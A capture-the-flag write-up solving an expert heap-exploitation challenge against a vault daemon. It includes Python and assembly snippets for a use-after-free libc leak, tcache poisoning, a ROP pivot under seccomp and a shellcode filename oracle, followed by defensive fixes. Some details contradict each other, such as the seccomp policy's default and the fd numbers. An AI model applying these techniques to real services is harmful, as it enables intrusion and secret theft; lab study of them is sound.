# Unfathomable — UAF → arbitrary R/W → seccomp-safe ROP → filename oracle sweep

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | The Final Broadcast |
| **Category** | Binary Exploitation (BX) |
| **Difficulty** | Expert · 340 pts |
| **Target** | `10.0.54.237:9700` — provisioning-vault daemon |
| **Flag** | `FLAG{Vho5y6k77qCeMpPxrVkAotEyzgEGXTiE}` |

**Print edition:** [`pdf/unfathomable.pdf`](../pdf/unfathomable.pdf)


## TL;DR

`provisioning_vault` is a menu-driven "in-memory provisioning record" daemon with a textbook
use-after-free: `do_retire` frees `record->data` and clears `active`, but never removes the record
from the slot array, and `do_view`/`do_edit` only check the pointer. On top of that sits a strict
seccomp allow-list (`read/write/open/openat/close/brk/mmap/mprotect/munmap/exit_group` — `execve`
killed). We leak libc from the unsorted bin, tcache-poison a `0x50` bin for arbitrary read/write, read
`__environ` to find the stack, pivot with `leave; ret` into an `openat/read/write` ROP chain, then
deploy mprotect-ed shellcode as a 20-paths-per-connection `openat` oracle. The token was *not* in
memory (contradicting the brief); a 3,080-candidate filename sweep found it on disk at
`/vault/bootstrap.secret`.

## The brief

> Fathomline Acoustics builds and provisions field calibration equipment for the Signal Grid, the
> Relay's reach into telemetry and field hardware that carries The Broadcaster's attacks to the ground.
> The taskforce has traced one of the Relay's provisioning secrets into a hardened provisioning-vault
> daemon Fathomline keeps running on TCP port 9700. The service manages in-memory provisioning records
> for field calibration equipment, and a master provisioning token is loaded into the running process
> at startup and never written to disk, logs, or environment variables. Break into the running service
> and recover it. All standard memory protections are in force.

**Flag format:** `FLAG{recovered_token}` · **Skills:** use-after-free, tcache poisoning, arbitrary R/W, ROP, seccomp, shellcode oracle

## What we were looking at

| Item | Detail |
|---|---|
| Target | `10.0.54.237:9700` (TCP) |
| Service | `provisioning_vault` — non-stripped x86-64 PIE ELF, 22,432 bytes, symbols present |
| Supplied artefacts | `provisioning_vault` + `libc.so.6` (Ubuntu GLIBC 2.35-0ubuntu3.14) + `ld-linux-x86-64.so.2` |
| Credentials | none — the token is the objective |

```text
$ checksec --file=provisioning_vault
Arch: amd64-64-little | RELRO: Full RELRO | Stack: Canary found | NX: NX enabled | PIE: PIE enabled
Symbols: present  (.debug_info, function names: do_create, do_edit, do_view, do_retire)
```

The binary ships with DWARF, so the `record_t` layout (`name[32]`, `data` at `0x20`, `capacity` `0x28`,
`length` `0x30`, `active` `0x38`) was available without guessing.

## Attack chain at a glance

```text
 [1] UAF in the slot array     do_retire frees record->data, clears active, keeps the pointer
      │  View/Edit only validate the pointer  →  stale chunk still readable/writable
      ▼
 [2] Unsorted bin              retire a 0x500 chunk → View → main_arena+0x60 (libc+0x21ace0)
      ▼
 [3] tcache poison 0x50        Create returns a chunk overlapping a stale record_t
      │  fake {name[32], data, capacity, length, active=1}  →  arbitrary read/write
      ▼
 [4] PIE base                  __environ (libc+0x222200) → saved return of
      │  do_edit (low bits 0xecd) → PIE base, then a leave;ret pivot
      │  leave;ret pivot → ROP chain out of the top chunk
      ▼
 [5] seccomp                   openat/read/write only (execve = KILL)
      │  stage 2: mprotect RWX + shellcode using openat as a path-existence oracle
      └─▶ /vault/bootstrap.secret
          FLAG{Vho5y6k77qCeMpPxrVkAotEyzgEGXTiE}
```

## Reconnaissance

1. Surface and seccomp.

```bash
$ nmap -Pn -n -p- --min-rate 3000 --open 10.0.54.237
9700/tcp open  board-roar

$ nc 10.0.54.237 9700
1) Create  2) Edit  3) View  4) Retire  5) Exit
```

2. Decode the seccomp filter from `install_seccomp_filter()`: allowed are `read, write, open, close,
mmap, mprotect, munmap, brk, exit_group, openat`; **killed** are `execve` (59) and `execveat` (322)
via `SECCOMP_RET_KILL`. That is a strong signal about the intended ending: the token must be read with
`open`/`read`/`write`, not a shell.

3. The service is started by `/usr/local/bin/run_vault.sh`, which loads the binary through the bundled
loader (also putting the PIE base up in the mmap region).

## The investigation

### Hypothesis 1 — the UAF is the primitive

`do_retire(index)` is `free(rec->data); rec->active = 0;` — no NULL-out, no slot removal. `do_view` and
`do_edit` validate only `vault_records[idx] != NULL`, then use `rec->data/capacity/length` directly.
That gives read-after-free (libc leak) *and* write-after-free — enough to fake a `record_t` and get
arbitrary read/write through the program's own accessors.

### Hypothesis 2 — the token is in process memory

The brief says so. We tested directly, with more coverage than the obvious: every writable mapping of
every object in the link_map chain, the heap (`heap_top ± 0x40000`), the stack (`__environ ± 0x40000`),
scanned for `FLAG{`, 12+ hex, and 12+ alphanumeric runs. Hits were only dynamic-symbol names and one
18-hex string inside libseccomp's own state — **no token**. `/proc/self/environ`, `/proc/1/environ`,
`/proc/1/cmdline`, `/proc/1/maps`, `/proc/1/mountinfo` all came back clean. The "loaded at startup"
sentence is narrative, not deployment reality.

### Hypothesis 3 — find the file by guessing

Every obvious name failed (the sibling *Notes to Self* challenge uses `/srv/vault/.bootstrap_secret`;
here `/vault/.bootstrap_secret`, `/flag`, `/flag.txt`, `/tmp/*`, `/opt/*` all failed). The break came
from making the search systematic — a combinatorial `dir × base × suffix` sweep driven by an
`openat` oracle.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Scan process memory for the token | no `FLAG{` / hex / alnum hit anywhere | the token is not in memory |
| Hand-guessed filenames (~200) | all failed | the real name is not on the obvious list |
| Per-path ROP chain for every candidate | too slow (fresh process + ~1.5 kB chain each) | needed a batched oracle |
| `do_edit` arbitrary write with `capacity == len` | NUL terminator zeroed the qword after the saved RIP; crash in `leave; ret` | over-declare `capacity` for stack writes |
| `pie` from the stack heuristic | occasionally an `ld.so` address (still `\x7fELF`) | verify base by content, not magic |

The pattern: the exploit chain was sound from the start, but the *objective* was not where the brief
said it was, and the *location* search needed a faster tool than one chain per guess.

## The breakthrough

The decisive observation was that with only `open/read/write` in the seccomp allow-list, every question
about the filesystem has to be asked as "does this exact path open?". A per-path ROP chain is ~1.5 kB
and needs a fresh process each time; the unrolled shellcode oracle answers 20 paths per process and
returns fds/errnos in a compact table, which made a 3,000-path sweep practical (~15 minutes). It hit
at candidate ~2400: `HIT /vault/bootstrap.secret fd=5` — note `bootstrap.secret` (dot *inside* the name)
rather than the sibling challenge's `.bootstrap_secret`.

## Exploitation

### 1. libc base from the unsorted bin

```python
s0 = v.create(b"AAAA", 0x500)      # 0x510 chunk, not adjacent to top
v.create(b"GUARD", 0x20)           # stops consolidation with top
v.retire(s0)                       # freed -> unsorted bin
fd, bk = unpack("<QQ", v.view(s0)["data"][:16])
libc = max(fd, bk) - 0x21ace0      # main_arena+0x60 (GLIBC 2.35)
```

### 2. Arbitrary read/write from a poisoned tcache bin

```python
A = v.create(b"AAAA", 0x40); B = v.create(b"BBBB", 0x40)
v.retire(A); v.retire(B)           # 0x50 bin: A -> B -> NULL
v.create(b"CCCC", 0x20)            # header chunk
D = v.create(b"DDDD", 0x40)        # D overlaps a stale record_t
```

`set_fake(ptr, length, capacity)` writes a fake `record_t` through `D`, then `view(slot_fake)` reads and
`edit(slot_fake)` writes any address. Two real gotchas: `do_edit` stores a `\x00` at `data + capacity`
(a forgotten out-of-bounds terminator) — set `capacity` far beyond the payload (`0x3f0`) for stack
writes — and `do_view` prints a header line before the data, so `\n` in a target string breaks naive
parsing.

### 3. Stack: `__environ` → saved RIP → PIE base

```python
env = u64(read(libc + 0x222200, 8))          # __environ
dump = read(env - 0x6000, 0x6000)
cands = [(addr, u64(dump[i:i+8]) - 0x1ecd)
         for i in range(0, len(dump)-8, 8)
         if (u64(dump[i:i+8]) & 0xfff) == 0xecd and u64(dump[i:i+8]) > 0x10000]
S, pie = cands[-1]                            # saved RIP of do_edit, and PIE base
assert read(pie, 4) == b"\x7fELF"
```

### 4. ROP under seccomp

The chain is written into the top chunk (`heap_top + 0x10`), then the saved return slot is overwritten
with `{chain_area - 8, leave; ret}` to pivot. Each step is a pure syscall gadget
(`pop rax; pop rdi; pop rsi; pop rdx; syscall`):

```python
emit(libc, 257, -100, path_addr, 0)   # openat(AT_FDCWD, path, O_RDONLY)
emit(libc, 0,   3, buf, 0x400)        # read
emit(libc, 1,   1, buf, 0x400)        # write to the socket
emit(libc, 3,   fd, 0, 0)             # close
```

The socket is inherited as fd 3, so output arrives on the same TCP connection.

### 5. Second stage: shellcode oracle

Stage 1 is a short chain doing `mprotect(page, 0x1000, RWX)` then jumping into hand-assembled shellcode
in the binary's RW page at `pie + 0x4000`. The shellcode is a fully unrolled `openat` oracle — one
85-byte block per candidate path:

```asm
mov eax, 257 ; mov edi, -100 ; lea rsi, [rip+table]; add rsi, OFF
xor edx, edx ; xor r10d, r10d ; syscall
mov [rip+res], rax                      ; fd or -errno
```

The payload (code + path table) must fit 0x1000 bytes, capping a connection at ~20 paths; the sweep was
batched 20 per connection.

### 6. Reading the token

```text
$ python3 ftool.py /vault/bootstrap.secret
[+] Opening connection to 10.0.54.237:9700: Done
== /vault/bootstrap.secret                  b'FLAG{Vho5y6k77qCeMpPxrVkAotEyzgEGXTiE}'
```

## Capturing the flag

```text
FLAG{Vho5y6k77qCeMpPxrVkAotEyzgEGXTiE}
```

Verified twice from independent connections, identical result. Format matches `FLAG{recovered_token}`
(32-character base62 body), and the value came through the `openat/read/write` file-reader — the exact
path the seccomp allow-list was built to permit.

## How we solved it — reasoning

- **Read the crash surface before writing the exploit.** The DWARF gave the function set and the exact
  `record_t` layout; the first thing that mattered was the *seccomp list* — `openat` present, `execve`
  killed — which dictated the whole ending and told us in advance which payloads were pointless.
- **Why the UAF is the intended primitive.** `do_retire` frees `rec->data` and zeroes `active` but
  leaves the slot pointer; `do_view`/`do_edit` validate only the pointer, so the dangling chunk is
  still reachable — read-after-free and write-after-free, exactly what is needed to fake a `record_t`.
- **Correlating local binaries with the live one mattered later.** We diffed the live binary's first
  pages against the handout (0 differing bytes) and sampled live libc pages against the bundled
  `libc.so.6` (identical) — which ruled out a "patched libc constructor that loads the token" theory.
- **Two bugs in our own exploit cost time.** `do_edit`'s out-of-bounds NUL (`data[capacity] = 0`) made
  stack writes lossy; and the stack-heuristic `pie` occasionally matched an `ld.so` address, so the
  assertion had to be by content (diff against the handout), not `\x7fELF`.
- **Why the oracle was worth building.** With `getdents64` absent from the allow-list, directory
  listing is impossible; the only way to see a filename is to enumerate candidates, and the unrolled
  shellcode made a 3,080-path sweep (~15 min) practical instead of theoretical. The sweep was built
  combinatorially — `dir × base × suffix` over 22 bases (`master`, `provision`, `provisioning`, `vault`,
  `bootstrap`, `relay`, `signal`, `fathomline`, …), 14 suffixes (empty, `_token`, `_secret`, `.secret`,
  `.token`, `.b64`, …) and 10 directories — rather than by hand-guessing names, and it hit at candidate
  ~2400.

## Traps and gotchas

- **`do_edit` writes `data[capacity] = 0`** — over-declare `capacity` when writing to stack/pointers or
  the NUL clobbers the value you are preserving.
- **The 0x1000-byte executable page bounds the shellcode to ~20 oracle blocks** — larger payloads die
  during setup with an EOF, not an error message.
- **`pie` from the stack is occasionally an `ld.so` address** — assert by content, not magic.
- **The seccomp filter *kills* (`SIGSYS`) rather than denies on `execve`** — a wrong turn takes the
  whole connection with no partial output, which can look like a network fault.
- **Paths are case- and punctuation-sensitive** — `/vault/bootstrap.secret` exists while
  `/vault/.bootstrap_secret` does not; existence needs combinatorial sweeps, not better vocabulary.
- **The token is not in memory despite the brief** — test that claim with a full mapping scan before
  assuming a memory-leak path; here it forced a filesystem oracle and a 3,080-candidate sweep.

## Defending against this

- **NULL the slot and the data pointer on retire** — `rec->data = NULL; slot[idx] = NULL;` removes the
  dangling reference that makes the UAF reachable.
- **Validate `active` in `do_view`/`do_edit`, not just the pointer** — a retired record must be
  unreadable and unwritable through every accessor.
- **Don't ship DWARF on a production daemon** — the symbols and `record_t` layout turned a reverse
  engineering exercise into a guided one.
- **Fix the out-of-bounds NUL terminator** — `data[capacity] = 0` when `length == capacity` is a latent
  write out of bounds that the arbitrary-write path abused.
- **Keep secrets out of predictable filesystem paths**, and don't advertise them in the brief — the
  only thing that made `bootstrap.secret` findable was a combinatorial oracle; a random, non-guessable
  path (or a token delivered over the socket, not from disk) would have defeated it.
- **Harden the seccomp policy itself.** The filter's default action is allow, with `execve`/`execveat`
  killed; flipping to deny-by-default and adding only the syscalls the daemon genuinely needs would
  have removed `openat` and the filesystem oracle that located the token.

## Appendix — offsets (GLIBC 2.35)

| symbol | offset |
|---|---|
| `main_arena + 0x60` | `0x21ace0` |
| `__environ` | `0x222200` |
| saved RIP of `do_edit` | low 12 bits `0xecd` |

## Tags

`pwn`, `heap`, `use-after-free`, `unsorted-bin-leak`, `tcache-poisoning`, `arbitrary-read-write`, `stack-pivot`, `rop`, `seccomp`, `openat-oracle`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(`10.0.54.237`), which expired at the end of the event; transcripts are the ones captured during the
solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
